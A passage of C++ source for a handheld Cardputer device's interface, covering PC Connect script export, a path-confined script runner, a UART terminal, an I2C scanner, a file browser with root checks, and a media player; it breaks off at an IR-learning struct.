                     "- StickS3 GPS is Grove UART (RX G10 / TX G9).")));
}

Screen make_pcconnect_needs(VM& vm, AssetManager& assets) {
    return make_info(vm, assets, tr("What you need"),
                     sfmt(view::device_key_hint(tr("# Hardware\n"
                         "- Hub: M5StickS3 and/or Cardputer ADV with kvxputer (full build)\n"
                         "- Host: this Cardputer Zero (or a Linux/macOS PC)\n"
                         "- Data-capable USB cable (hub -> host). One or both devices.\n"
                         "\n"
                         "# Software on the host\n"
                         "- Native Zero UI talks USB directly (no Python required)\n"
                         "- Optional Python 3.8+ and pyserial for kvxctl.py / pcconnect.py\n"
                         "- User in uucp (Arch) or dialout (Debian/Ubuntu)\n"
                         "\n"
                         "# On the hub\n"
                         "- Home screen is enough; the host can open PC Connect\n"
                         "- Close other serial monitors (pio, Arduino, …)\n"
                         "\n"
                         "# Optional modules\n"
                         "- RFID2, Unit NFC, PaHub 2.1, GPS v1.1, RF433R, RF433T, IR RX\n"
                         "\n"
                         "# Export path\n%s")),
                         pcconnect_export_dir().c_str()));
}

Screen make_pcconnect_scripts(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::PcConnectScripts;
    const fs::path root = pcconnect_bundle_root(assets);
    if (root.empty()) {
        return make_info(vm, assets, "PC Connect", "Bundled scripts missing from assets."); // i18n-ignore: error
    }

    if (st.name == "view") {
        if (!safe_rel_path(st.arg)) return make_info(vm, assets, "PC Connect", "Bad path");
        const fs::path path = root / st.arg;
        std::error_code ec;
        if (!fs::is_regular_file(path, ec)) return make_info(vm, assets, "PC Connect", "Not found: " + st.arg);
        const std::string text = read_text_file(path.string());
        std::ostringstream body;
        body << "# " << st.arg << "\n\n";
        int n = 0;
        for (const auto& l : split_lines(text)) {
            body << l << '\n';
            if (++n >= 120) {
                body << "\n… truncated …\n";
                break;
            }
        }
        return make_info(vm, assets, st.arg, body.str());
    }

    std::vector<MenuEntry> e;
    e.push_back({tr("How to use"), [&vm]() { vm.open_tool(ToolId::PcConnectHowTo); }});
    e.push_back({tr("What you need"), [&vm]() { vm.open_tool(ToolId::PcConnectNeeds); }});
    e.push_back({tr("Export all to config"), [&vm]() { vm.open_tool(ToolId::PcConnectExport); }});
    for (const auto& rel : list_pcconnect_scripts(root)) {
        e.push_back(stage_entry(vm, id, rel, "view", rel));
    }
    if (e.size() <= 3) e.push_back({tr("(no scripts found)"), [&vm]() { vm.go_back(); }});
    return make_options(vm, assets, tr("PC Connect scripts"), std::move(e));
}

Screen make_pcconnect_export(VM& vm, AssetManager& assets) {
    const fs::path root = pcconnect_bundle_root(assets);
    const std::string dest = pcconnect_export_dir();
    return make_run(vm, assets, tr("Export PC Connect"), [root, dest](Cancel& cancel, const Log& log, const Status& status) {
        (void)cancel;
        status(N_("Copying scripts…"));
        if (root.empty()) {
            log("bundled PC Connect scripts not found");
            return;
        }
        std::string err;
        if (!copy_pcconnect_tree(root, dest, err)) {
            log(err.empty() ? "export failed" : err);
            return;
        }
        log("Exported to:");
        log(dest);
        log("");
        log("On a PC:");
        log("  cd " + dest);
        log("  pip install -r requirements.txt");
        log("  python3 pcconnect.py");
        log("");
        log("Cardputer must run PC Connect.");
    });
}

Worker script_worker(std::string name) {
    return [name](Cancel& cancel, const Log& log, const Status& status) {
        const std::string sdir = ensure_subdir("scripts");
        const std::string data_root = ensure_subdir("script-data");
        std::string err;
        const std::string path = platform::resolve_under_root(sdir, name, err);
        if (path.empty() || !safe_file_name(name)) {
            log("bad script name");
            return;
        }
        const std::string text = read_text_file(path);
        if (text.empty() && !fs::exists(path)) {
            log("script not found");
            return;
        }
        log("file ops confined to " + data_root);
        int n = 0;
        for (const auto& raw : split_lines(text)) {
            if (cancel) return;
            ++n;
            const std::string line = trim(raw);
            if (line.empty() || line[0] == '#') continue;
            const auto sp = line.find(' ');
            const std::string cmd = sp == std::string::npos ? line : line.substr(0, sp);
            const std::string rest = sp == std::string::npos ? "" : trim(line.substr(sp + 1));
            status(sfmt("line %d: %s", n, cmd.c_str()));
            if (cmd == "print") {
                log(rest);
            } else if (cmd == "sleep") {
                const int secs = std::max(0, std::min(60, std::atoi(rest.c_str())));
                if (!sleep_cancel(cancel, secs * 1000)) return;
            } else if (cmd == "write") {
                const auto sp2 = rest.find(' ');
                const std::string rel = sp2 == std::string::npos ? rest : rest.substr(0, sp2);
                const std::string content = sp2 == std::string::npos ? "" : trim(rest.substr(sp2 + 1));
                const std::string abs = platform::resolve_under_root(data_root, rel, err);
                if (abs.empty() || rel.find("..") != std::string::npos) {
                    log(sfmt("line %d: path rejected", n));
                    return;
                }
                std::error_code ec;
                fs::create_directories(fs::path(abs).parent_path(), ec);
                if (!write_text_file(abs, content + "\n")) {
                    log(sfmt("line %d: write failed", n));
                    return;
                }
                log("wrote " + rel);
            } else if (cmd == "read") {
                const std::string abs = platform::resolve_under_root(data_root, rest, err);
                if (abs.empty() || rest.find("..") != std::string::npos) {
                    log(sfmt("line %d: path rejected", n));
                    return;
                }
                const std::string content = read_text_file(abs);
                if (content.empty() && !fs::exists(abs)) log(sfmt("line %d: no such file", n));
                else {
                    for (const auto& cl : split_lines(content)) log(printable(cl));
                }
            } else {
                log(sfmt("line %d: unknown command '%s'", n, cmd.c_str()));
                return;
            }
        }
        log("script finished");
    };
}

Screen make_scripts(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::ScriptsRunner;
    if (st.name == "run") {
        if (!safe_file_name(st.arg)) return make_info(vm, assets, "Scripts", "Bad script name");
        return make_run(vm, assets, st.arg, script_worker(st.arg));
    }
    const std::string dir = ensure_subdir("scripts");
    std::vector<std::string> names;
    std::error_code ec;
    for (const auto& de : fs::directory_iterator(dir, ec)) {
        std::error_code ec2;
        if (!de.is_regular_file(ec2)) continue;
        const std::string n = de.path().filename().string();
        if (safe_file_name(n)) names.push_back(n);
    }
    std::sort(names.begin(), names.end());
    std::vector<MenuEntry> e;
    for (const auto& n : names) e.push_back(stage_entry(vm, id, n, "run", n));
    if (e.empty()) e.push_back({sfmt(tr("No scripts in %s"), dir.c_str()), [&vm]() { vm.go_back(); }});
    return make_options(vm, assets, tr("Local scripts"), std::move(e));
}

Worker uart_worker(std::string arg) {
    return [arg](Cancel& cancel, const Log& log, const Status& status) {
        const auto toks = split_ws(arg);
        int baud = toks.empty() ? 115200 : std::atoi(toks[0].c_str());
        if (baud <= 0) baud = 115200;
        std::string to_send;
        if (toks.size() > 1) to_send = trim(arg.substr(arg.find(toks[1])));
        const std::string dev = platform::UartSession::default_grove_uart();
        platform::UartSession uart;
        std::string err;
        if (!uart.open(dev, baud, err)) {
            log(sfmt("open %s failed: %s", dev.c_str(), err.c_str()));
            return;
        }
        log(sfmt("%s @ %d baud", dev.c_str(), baud));
        status(sfmt("%s %d", dev.c_str(), baud));
        if (!to_send.empty()) {
            const std::string data = to_send + "\r\n";
            if (!uart.write_bytes(reinterpret_cast<const uint8_t*>(data.data()), data.size(), err)) log("write failed: " + err);
            else log("> " + to_send);
        }
        LineSplitter ls;
        while (!cancel) {
            std::string chunk;
            if (!uart.read_available(chunk, err)) {
                log("read error: " + err);
                break;
            }
            if (!chunk.empty()) ls.feed(chunk, log);
            else ls.emit(log);
            sleep_cancel(cancel, 50);
        }
        uart.close();
    };
}

Screen make_uart_shell(VM& vm, AssetManager& assets, const Stage& st) {
    if (st.name == "run") return make_run(vm, assets, tr("UART Shell"), uart_worker(st.arg));
    return ask_then(vm, assets, ToolId::UartShell, tr("UART Shell"), tr("baud [text to send], default 115200"), "115200", "run");
}

Screen make_bus_scan(VM& vm, AssetManager& assets) {
    return make_info_card(vm, assets, tr("Bus Scanner"), [](Cancel&, screen::InfoScreen::Fields& fields,
                                                        std::string& status, view::StatusPillKind& kind) {
        std::string err;
        const auto hits = platform::scan_all_i2c(err);
        if (!err.empty()) fields.push_back({"I2C", err});
        int last_bus = -2;
        for (const auto& h : hits) {
            if (h.bus != last_bus) {
                fields.push_back({"bus", std::to_string(h.bus)});
                last_bus = h.bus;
            }
            fields.push_back({"addr", sfmt("0x%02X", h.address)});
        }
        if (hits.empty() && err.empty()) fields.push_back({"I2C", tr("no devices found")});
        fields.push_back({"SPI0", "MOSI GPIO10 (19)"});
        fields.push_back({"SPI0", "MISO GPIO9 (21)"});
        fields.push_back({"SPI0", "SCLK GPIO11 (23)"});
        fields.push_back({"SPI0", "CE0 GPIO8 (24)"});
        fields.push_back({"SPI0", "CE1 GPIO7 (26)"});
        fields.push_back({"note", tr("Verify against your cap/board.")});
        status = hits.empty() ? "empty" : (std::to_string(hits.size()) + " hits");
        kind = hits.empty() ? view::StatusPillKind::Missing : view::StatusPillKind::Ok;
    });
}

Screen make_unit_scroll(VM& vm, AssetManager& assets) {
    std::string out;
    platform::run_shell("systemctl is-active scrolld 2>&1", out);
    std::string state = trim(out);
    if (state.empty()) state = "unknown";
    const bool active = state == "active";
    screen::InfoScreen::Fields fields = {
        {"service", "scrolld"},
        {"state", state},
        {"install", "see Unit_Scroll README"},
        {"docs", "modules_scripts/.../README.md"},
    };
    return make_info_card(vm, assets, tr("Unit Scroll"), std::move(fields), state,
                          active ? view::StatusPillKind::Ok : view::StatusPillKind::Missing);
}

// ---------------------------------------------------------------------------------------------
// Everyday apps: Files / Media / IR / Wi-Fi
// ---------------------------------------------------------------------------------------------

bool split_root_rel(const std::string& arg, std::string& root, std::string& rel) {
    root.clear();
    rel.clear();
    if (arg.empty()) return false;
    const auto c = arg.find(':');
    if (c == std::string::npos) {
        root = arg;
        return true;
    }
    root = arg.substr(0, c);
    rel = arg.substr(c + 1);
    return !root.empty();
}

std::string join_root_rel(const std::string& root, const std::string& rel) {
    if (rel.empty()) return root;
    return root + ":" + rel;
}

std::string parent_rel(const std::string& rel) {
    if (rel.empty()) return {};
    const auto slash = rel.find_last_of('/');
    if (slash == std::string::npos) return {};
    return rel.substr(0, slash);
}

std::string fmt_bytes(uintmax_t n) {
    if (n < 1024ull) return sfmt("%llu B", static_cast<unsigned long long>(n));
    if (n < 1024ull * 1024ull) return sfmt("%.1f KB", static_cast<double>(n) / 1024.0);
    if (n < 1024ull * 1024ull * 1024ull) return sfmt("%.1f MB", static_cast<double>(n) / (1024.0 * 1024.0));
    return sfmt("%.1f GB", static_cast<double>(n) / (1024.0 * 1024.0 * 1024.0));
}

std::vector<std::string> list_mount_roots() {
    std::vector<std::string> out;
    const char* home = std::getenv("HOME");
    if (home && *home) out.push_back(home);
    for (const char* base : {"/media", "/mnt"}) {
        std::error_code ec;
        if (!fs::is_directory(base, ec)) continue;
        for (const auto& de : fs::directory_iterator(base, ec)) {
            std::error_code ec2;
            if (de.is_directory(ec2)) out.push_back(de.path().string());
        }
    }
    return out;
}

bool looks_binary(const std::string& data) {
    for (unsigned char c : data) {
        if (c == 0) return true;
    }
    return false;
}

bool is_csv_name(const std::string& name) {
    return lower(fs::path(name).extension().string()) == ".csv";
}

bool is_text_filename(const std::string& name) {
    if (name.empty() || name.find('/') != std::string::npos || name == "." || name == "..") return false;
    const std::string e = lower(fs::path(name).extension().string());
    static constexpr const char* kOk[] = {
        ".txt", ".md", ".markdown", ".json", ".log",  ".conf", ".cfg",  ".ini",  ".c",    ".h",
        ".cpp", ".hpp", ".cc",      ".cxx",  ".py",   ".sh",   ".bash", ".zsh",  ".xml",  ".html",
        ".htm", ".css", ".js",      ".ts",   ".tsx",  ".jsx",  ".yaml", ".yml",  ".toml", ".rs",
        ".go",  ".lua", ".rb",      ".pl",   ".sql",  ".csv",  ".tsv",  ".env",  ".cmake", ".mk",
        ".diff", ".patch", ".rst",  ".adoc", ".tex",  ".svg",
    };
    for (const char* ok : kOk) {
        if (e == ok) return true;
    }
    return false;
}

// In-memory file clipboard for the Files browser (paths only — not tools::clipboard).
struct FileClip {
    bool has{false};
    bool cut{false};
    std::string root;
    std::string rel;
};
FileClip& file_clip() {
    static FileClip c;
    return c;
}

std::string base_name(const std::string& rel) {
    if (rel.empty()) return {};
    const auto slash = rel.find_last_of('/');
    if (slash == std::string::npos) return rel;
    return rel.substr(slash + 1);
}

bool path_is_under_path(const std::string& parent, const std::string& child) {
    if (parent.empty() || child.empty()) return false;
    if (child == parent) return true;
    const std::string prefix = parent.back() == '/' ? parent : parent + "/";
    return child.size() > prefix.size() && child.compare(0, prefix.size(), prefix) == 0;
}

Screen make_files_browser(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::FilesBrowser;

    if (st.name == "preview" || st.name == "file" || st.name == "confirmdel" || st.name == "dodel" ||
        st.name == "edit" || st.name == "rename" || st.name == "dorename" || st.name == "props" ||
        st.name == "paste" || st.name == "sheet" || st.name == "sheetedit" || st.name == "newfile" ||
        st.name == "donewfile") {
        std::string root, rel;
        // dorename / paste / donewfile carry "root:rel|extra"
        std::string arg = st.arg;
        std::string extra;
        if (st.name == "dorename" || st.name == "paste" || st.name == "donewfile") {
            const auto bar = arg.find('|');
            if (bar != std::string::npos) {
                extra = arg.substr(bar + 1);
                arg = arg.substr(0, bar);
            }
        }
        if (!split_root_rel(arg, root, rel)) {
            return make_info(vm, assets, tr("Files"), "Bad path");
        }
        // Current-directory ops may have empty rel (the mount root itself).
        if (rel.empty() && st.name != "paste" && st.name != "newfile" && st.name != "donewfile" &&
            st.name != "props") {
            return make_info(vm, assets, tr("Files"), "Bad path");
        }
        std::string err;
        const std::string path = platform::resolve_under_root(root, rel, err);
        if (path.empty() || !platform::path_is_under_root(root, path)) {
            return make_info(vm, assets, tr("Files"),
                             "Path rejected: " + (err.empty() ? std::string("escapes root") : err));
        }

        if (st.name == "preview") {
            std::ifstream in(path, std::ios::binary);
            if (!in) return make_info(vm, assets, tr("Preview"), "Cannot open");
            std::string data(4096, '\0');
            in.read(data.data(), static_cast<std::streamsize>(data.size()));
            data.resize(static_cast<size_t>(std::max<std::streamsize>(0, in.gcount())));
            if (data.empty() || looks_binary(data)) {
                return make_info(vm, assets, shorten(rel, 28), tr("(binary/empty)"));
            }
            return make_info(vm, assets, shorten(rel, 28), data);
        }

        auto open_sheet = [&](bool start_edit) -> Screen {
            std::error_code ec;
            if (!fs::is_regular_file(path, ec)) return make_info(vm, assets, "CSV", "Not a file");
            const auto sz = fs::file_size(path, ec);
            if (ec) return make_info(vm, assets, "CSV", "Unreadable");
            if (sz > screen::CsvSheetScreen::kMaxBytes) {
                return make_info(vm, assets, "CSV", "File too large (max 32 KiB)");
            }
            std::string data;
            if (sz > 0) {
                std::ifstream in(path, std::ios::binary);
                if (!in) return make_info(vm, assets, "CSV", "Cannot open");
                data.assign(static_cast<size_t>(sz), '\0');
                in.read(data.data(), static_cast<std::streamsize>(data.size()));
                data.resize(static_cast<size_t>(std::max<std::streamsize>(0, in.gcount())));
                if (looks_binary(data)) return make_info(vm, assets, "CSV", "Binary file");
            }
            return std::make_unique<screen::CsvSheetScreen>(vm, assets, root, rel, std::move(data), start_edit);
        };

        if (st.name == "sheet" || st.name == "sheetedit") return open_sheet(st.name == "sheetedit");

        if (st.name == "edit") {
            if (is_csv_name(rel)) return open_sheet(true);
            std::error_code ec;
            if (!fs::is_regular_file(path, ec)) {
                return make_info(vm, assets, tr("Edit"), "Not a file");
            }
            const auto sz = fs::file_size(path, ec);
            if (ec) return make_info(vm, assets, tr("Edit"), "Unreadable");
            if (sz > screen::FileTextScreen::kMaxBytes) {
                return make_info(vm, assets, tr("Edit"), "File too large (max 32 KiB)");
            }
            std::string data;
            if (sz > 0) {
                std::ifstream in(path, std::ios::binary);
                if (!in) return make_info(vm, assets, tr("Edit"), "Cannot open");
                data.assign(static_cast<size_t>(sz), '\0');
                in.read(data.data(), static_cast<std::streamsize>(data.size()));
                data.resize(static_cast<size_t>(std::max<std::streamsize>(0, in.gcount())));
                if (looks_binary(data)) return make_info(vm, assets, tr("Edit"), "Binary file");
            }
            return std::make_unique<screen::FileTextScreen>(vm, assets, root, rel, std::move(data));
        }

        if (st.name == "rename") {
            const std::string cur = base_name(rel);
            return make_prompt(vm, assets, tr("Rename"), tr("new name (one line)"), cur,
                               [&vm, id, root, rel](const std::string& v) {
                                   const std::string name = trim(v);
                                   if (name.empty() || name.find('/') != std::string::npos || name == "." ||
                                       name == "..") {
                                       nav_info(vm, "Invalid name");
                                       return;
                                   }
                                   nav(vm, id, "dorename", join_root_rel(root, rel) + "|" + name);
                               });
        }

        if (st.name == "dorename") {
            const std::string newname = trim(extra);
            if (newname.empty() || newname.find('/') != std::string::npos) {
                return make_info(vm, assets, tr("Rename"), "Invalid name");
            }
            const std::string dest_rel = parent_rel(rel).empty() ? newname : (parent_rel(rel) + "/" + newname);
            std::string derr;
            const std::string dest = platform::resolve_under_root(root, dest_rel, derr);
            if (dest.empty() || !platform::path_is_under_root(root, dest)) {
                return make_info(vm, assets, tr("Rename"),
                                 "Path rejected: " + (derr.empty() ? std::string("escapes root") : derr));
            }
            std::error_code ec;
            if (fs::exists(dest, ec)) return make_info(vm, assets, tr("Rename"), "Already exists");
            fs::rename(path, dest, ec);
            if (ec) return make_info(vm, assets, tr("Rename"), "Failed: " + ec.message());
            return make_files_browser(vm, assets, Stage{"browse", join_root_rel(root, parent_rel(rel))});
        }

        if (st.name == "paste") {
            auto& clip = file_clip();
            if (!clip.has) return make_info(vm, assets, tr("Paste"), tr("Clipboard empty"));
            std::string serr;
            const std::string src = platform::resolve_under_root(clip.root, clip.rel, serr);
            if (src.empty() || !platform::path_is_under_root(clip.root, src)) {
                clip.has = false;
                return make_info(vm, assets, tr("Paste"), "Source rejected");
            }
            const std::string name = base_name(clip.rel);
            if (name.empty()) return make_info(vm, assets, tr("Paste"), "Bad source name");
            const std::string dest_rel = rel.empty() ? name : (rel + "/" + name);
            std::string derr;
            const std::string dest = platform::resolve_under_root(root, dest_rel, derr);
            if (dest.empty() || !platform::path_is_under_root(root, dest)) {
                return make_info(vm, assets, tr("Paste"),
                                 "Dest rejected: " + (derr.empty() ? std::string("escapes root") : derr));
            }
            std::error_code ec;
            if (fs::exists(dest, ec)) return make_info(vm, assets, tr("Paste"), "Already exists");
            if (path_is_under_path(src, dest)) {
                return make_info(vm, assets, tr("Paste"), "Cannot paste into itself");
            }
            if (clip.cut) {
                fs::rename(src, dest, ec);
                if (ec) {
                    // Cross-device rename may fail; fall back to copy+remove.
                    fs::copy(src, dest, fs::copy_options::recursive | fs::copy_options::overwrite_existing, ec);
                    if (ec) return make_info(vm, assets, tr("Paste"), "Move failed: " + ec.message());
                    fs::remove_all(src, ec);
                }
                clip.has = false;
            } else {
                fs::copy(src, dest, fs::copy_options::recursive | fs::copy_options::overwrite_existing, ec);
                if (ec) return make_info(vm, assets, tr("Paste"), "Copy failed: " + ec.message());
            }
            return make_files_browser(vm, assets, Stage{"browse", join_root_rel(root, rel)});
        }

        if (st.name == "newfile") {
            return make_prompt(vm, assets, tr("New file"), "name.txt / .md / .json / …", "", // i18n-ignore: names
                               [&vm, id, root, rel](const std::string& v) {
                                   const std::string name = trim(v);
                                   if (!is_text_filename(name)) {
                                       nav_info(vm, tr("Use a text name (.txt .md .json …)"));
                                       return;
                                   }
                                   nav(vm, id, "donewfile", join_root_rel(root, rel) + "|" + name);
                               });
        }

        if (st.name == "donewfile") {
            const std::string newname = trim(extra);
            if (!is_text_filename(newname)) {
                return make_info(vm, assets, tr("New file"), tr("Use a text name (.txt .md .json …)"));
            }
            const std::string dest_rel = rel.empty() ? newname : (rel + "/" + newname);
            std::string derr;
            const std::string dest = platform::resolve_under_root(root, dest_rel, derr);
            if (dest.empty() || !platform::path_is_under_root(root, dest)) {
                return make_info(vm, assets, tr("New file"),
                                 "Path rejected: " + (derr.empty() ? std::string("escapes root") : derr));
            }
            std::error_code ec;
            if (fs::exists(dest, ec)) return make_info(vm, assets, tr("New file"), "Already exists");
            {
                std::ofstream out(dest, std::ios::binary | std::ios::trunc);
                if (!out) return make_info(vm, assets, tr("New file"), "Cannot create");
            }
            return make_files_browser(vm, assets, Stage{"edit", join_root_rel(root, dest_rel)});
        }

        if (st.name == "props") {
            std::error_code ec;
            const bool is_dir = fs::is_directory(path, ec);
            const std::string name = rel.empty() ? fs::path(root).filename().string() : base_name(rel);
            if (!is_dir) {
                uintmax_t sz = fs::file_size(path, ec);
                screen::InfoScreen::Fields fields = {
                    {N_("Name"), name},
                    {N_("Path"), shorten(rel, 40)},
                    {N_("Type"), tr("File")},
                    {N_("Size"), fmt_bytes(ec ? 0 : sz)},
                };
                return make_info_card(vm, assets, tr("Properties"), std::move(fields));
            }
            // Folder totals off the UI thread, capped so a deep tree does not freeze.
            return make_info_card(vm, assets, tr("Properties"),
                                  [path, name, rel](Cancel& cancel, screen::InfoScreen::Fields& out,
                                                    std::string& status, view::StatusPillKind& kind) {
                                      size_t files = 0;
                                      size_t folders = 0;
                                      size_t seen = 0;
                                      constexpr size_t kCap = 4096;
                                      bool partial = false;
                                      std::error_code ec;
                                      for (auto it = fs::recursive_directory_iterator(
                                               path, fs::directory_options::skip_permission_denied, ec);
                                           it != fs::recursive_directory_iterator(); ++it) {
                                          if (cancel) break;
                                          if (ec) break;
                                          ++seen;
                                          if (seen > kCap) {
                                              partial = true;
                                              break;
                                          }
                                          std::error_code ec2;
                                          if (it->is_directory(ec2)) ++folders;
                                          else ++files;
                                      }
                                      out = {
                                          {N_("Name"), name},
                                          {N_("Path"), shorten(rel, 40)},
                                          {N_("Type"), tr("Folder")},
                                          {N_("Files"), std::to_string(files) + (partial ? "+" : "")},
                                          {N_("Folders"), std::to_string(folders) + (partial ? "+" : "")},
                                      };
                                      status = partial ? N_("partial") : "OK";
                                      kind = view::StatusPillKind::Ok;
                                  });
        }

        if (st.name == "file") {
            // Legacy file options page — keep for any stale navigation.
            std::vector<MenuEntry> e;
            e.push_back(stage_entry(vm, id, tr("Preview"), "preview", join_root_rel(root, rel)));
            e.push_back(stage_entry(vm, id, tr("Delete..."), "confirmdel", join_root_rel(root, rel)));
            e.push_back(stage_entry(vm, id, tr("Back"), "browse", join_root_rel(root, parent_rel(rel))));
            return make_options(vm, assets, shorten(rel, 28), std::move(e));
        }

        if (st.name == "confirmdel") {
            std::vector<MenuEntry> e;
            e.push_back(stage_entry(vm, id, tr("Yes, delete"), "dodel", join_root_rel(root, rel)));
            e.push_back(stage_entry(vm, id, tr("No"), "browse", join_root_rel(root, parent_rel(rel))));
            return make_options(vm, assets, tr("Delete?"), std::move(e));
        }

        // dodel
        {
            std::error_code ec;
            fs::remove_all(path, ec);
            if (ec) return make_info(vm, assets, tr("Delete"), "Failed: " + ec.message());
            return make_files_browser(vm, assets, Stage{"browse", join_root_rel(root, parent_rel(rel))});
        }
    }

    if (st.name == "browse") {
        std::string root, rel;
        if (!split_root_rel(st.arg, root, rel)) return make_info(vm, assets, tr("Files"), "Bad root");
        std::string err;
        const std::string dir = platform::resolve_under_root(root, rel, err);
        if (dir.empty() || !platform::path_is_under_root(root, dir)) {
            return make_info(vm, assets, tr("Files"),
                             "Path rejected: " + (err.empty() ? std::string("escapes root") : err));
        }
        std::error_code ec;
        if (!fs::is_directory(dir, ec)) return make_info(vm, assets, tr("Files"), "Not a directory");

        struct Row {
            std::string name;
            bool is_dir{false};
            uintmax_t size{0};
        };
        std::vector<Row> rows;
        for (const auto& de : fs::directory_iterator(dir, ec)) {
            if (ec) break;
            const std::string name = de.path().filename().string();
            if (name.empty()) continue;  // hidden dotfiles/folders are shown by default
            std::error_code ec2;
            Row r;
            r.name = name;
            r.is_dir = de.is_directory(ec2);
            if (!r.is_dir) {
                std::error_code ec3;
                r.size = fs::file_size(de.path(), ec3);
            }
            rows.push_back(std::move(r));
        }
        std::sort(rows.begin(), rows.end(), [](const Row& a, const Row& b) {
            if (a.is_dir != b.is_dir) return a.is_dir > b.is_dir;
            return lower(a.name) < lower(b.name);
        });

        struct Meta {
            bool item{false};  // false = header / nav row (no Tab menu)
            bool is_dir{false};
            std::string child_rel;
            std::string label;
        };
        std::vector<MenuEntry> e;
        std::vector<Meta> meta;
        e.push_back({sfmt(tr("Root: %s"), shorten(root, 40).c_str()), [&vm]() { vm.go_back(); }});
        meta.push_back({false, false, {}, {}});
        if (!rel.empty()) {
            e.push_back(stage_entry(vm, id, "../", "browse", join_root_rel(root, parent_rel(rel))));
            meta.push_back({false, false, {}, {}});
        } else {
            e.push_back(stage_entry(vm, id, tr("Change root..."), "roots"));
            meta.push_back({false, false, {}, {}});
        }
        for (const auto& r : rows) {
            const std::string child = rel.empty() ? r.name : (rel + "/" + r.name);
            if (r.is_dir) {
                e.push_back(stage_entry(vm, id, r.name + "/", "browse", join_root_rel(root, child)));
                meta.push_back({true, true, child, r.name + "/"});
            } else {
                const char* stage = is_csv_name(r.name) ? "sheet" : "preview";
                e.push_back(stage_entry(vm, id, r.name + "  " + fmt_bytes(r.size), stage, join_root_rel(root, child)));
                meta.push_back({true, false, child, r.name});
            }
        }

        auto scr = std::make_unique<screen::OptionsListScreen>(vm, assets, tr("Browse"), std::move(e));
        const bool can_paste = file_clip().has;
        scr->set_tab_menu([&vm, id, root, rel, meta, can_paste](int i) -> std::vector<view::widgets::ContextAction> {
            const bool on_item =
                i >= 0 && i < static_cast<int>(meta.size()) && meta[static_cast<size_t>(i)].item;
            std::vector<view::widgets::ContextAction> acts;
            if (on_item) {
                const Meta& m = meta[static_cast<size_t>(i)];
                const std::string joined = join_root_rel(root, m.child_rel);
                acts.push_back({tr("Open"), view::ICON_CHECK,
                                [&vm, id, joined, is_dir = m.is_dir, csv = !m.is_dir && is_csv_name(m.label)]() {
                                    const char* stage = is_dir ? "browse" : (csv ? "sheet" : "preview");
                                    nav(vm, id, stage, joined);
                                }});
                acts.push_back({tr("Copy"), view::ICON_INFO, [root, child = m.child_rel]() {
                                    auto& c = file_clip();
                                    c.has = true;
                                    c.cut = false;
                                    c.root = root;
                                    c.rel = child;
                                }});
                acts.push_back({tr("Cut"), view::ICON_MINUS,
                                [root, child = m.child_rel]() {
                                    auto& c = file_clip();
                                    c.has = true;
                                    c.cut = true;
                                    c.root = root;
                                    c.rel = child;
                                },
                                true});
                acts.push_back({tr("Rename"), view::ICON_PDA_NOTES,
                                [&vm, id, joined]() { nav(vm, id, "rename", joined); }});
                if (!m.is_dir) {
                    acts.push_back(
                        {tr("Edit"), view::ICON_PDA_NOTES, [&vm, id, joined]() { nav(vm, id, "edit", joined); }});
                }
                acts.push_back({tr("Delete"), view::ICON_MINUS,
                                [&vm, id, joined]() { nav(vm, id, "confirmdel", joined); }, true});
                acts.push_back(
                    {tr("Properties"), view::ICON_INFO, [&vm, id, joined]() { nav(vm, id, "props", joined); }});
            } else {
                // Empty folder / nav rows: directory-scoped actions still available.
                acts.push_back(
                    {tr("Properties"), view::ICON_INFO,
                     [&vm, id, root, rel]() { nav(vm, id, "props", join_root_rel(root, rel)); }});
            }
            acts.push_back({tr("New File"), view::ICON_PLUS,
                            [&vm, id, root, rel]() { nav(vm, id, "newfile", join_root_rel(root, rel)); }});
            acts.push_back({tr("Paste"), view::ICON_PLUS,
                            [&vm, id, root, rel]() { nav(vm, id, "paste", join_root_rel(root, rel)); }, false,
                            can_paste});
            acts.push_back(view::favorite_context_action(vm, {}));
            return acts;
        });
        return scr;
    }

    // roots (default)
    std::vector<MenuEntry> e;
    for (const auto& root : list_mount_roots()) {
        e.push_back(stage_entry(vm, id, root, "browse", root));
    }
    if (e.empty()) e.push_back({tr("(no roots)"), [&vm]() { vm.go_back(); }});
    return make_options(vm, assets, tr("Files"), std::move(e));
}

bool is_audio_ext(const std::string& ext) {
    const std::string e = lower(ext);
    return e == ".wav" || e == ".mp3" || e == ".flac" || e == ".opus";
}

Worker media_play_worker(std::string path) {
    return [path](Cancel&, const Log& log, const Status& status) {
        status(N_("playing"));
        log(path);
        const auto ext = lower(fs::path(path).extension().string());
        if (ext != ".wav") log("non-wav: play_wav may fail");
        std::string err;
        if (!platform::play_wav(path, err)) log("play failed: " + err);
        else log("done");
    };
}

Screen make_media_player(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::MediaPlayer;
    const std::string media = ensure_subdir("media");

    if (st.name == "play") {
        if (st.arg.empty()) return make_info(vm, assets, tr("Media Player"), "No file");
        if (!platform::path_is_under_root(media, st.arg) && !platform::path_is_under_root(home_dir(), st.arg)) {
            return make_info(vm, assets, tr("Media Player"), "Path not under media/home");
        }
        return make_run(vm, assets, tr("Play"), media_play_worker(st.arg));
    }

    auto list_audio = [&](const std::string& root, const std::string& title) -> Screen {
        std::vector<MenuEntry> e;
        std::error_code ec;
        if (!fs::is_directory(root, ec)) {
            e.push_back({sfmt(tr("(missing %s)"), root.c_str()), [&vm]() { vm.go_back(); }});
            return make_options(vm, assets, title, std::move(e));
        }
        std::vector<fs::path> files;
        for (const auto& de : fs::directory_iterator(root, ec)) {
            std::error_code ec2;
            if (!de.is_regular_file(ec2)) continue;
            if (!is_audio_ext(de.path().extension().string())) continue;
            files.push_back(de.path());
        }
        std::sort(files.begin(), files.end());
        for (const auto& p : files) {
            const std::string path = p.string();
            const std::string label = p.filename().string();
            e.push_back(stage_entry(vm, id, label, "play", path));
        }
        if (e.empty()) e.push_back({tr("(no audio files)"), [&vm]() { vm.go_back(); }});
        return make_options(vm, assets, title, std::move(e));
    };

    if (st.name == "media") return list_audio(media, tr("Media folder"));
    if (st.name == "home") return list_audio(home_dir(), tr("Home audio"));

    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("Browse media folder"), "media"));
    e.push_back(stage_entry(vm, id, tr("Browse home"), "home"));
    return make_options(vm, assets, tr("Media Player"), std::move(e));
}

// Learn builds a remote (a list of named buttons) across several captures, then
// saves it as a Flipper .ir file. Each capture is a tools::ir::Signal (parsed NEC
// when decoded, otherwise raw timings so any protocol can be learned).
struct IrLearnState {
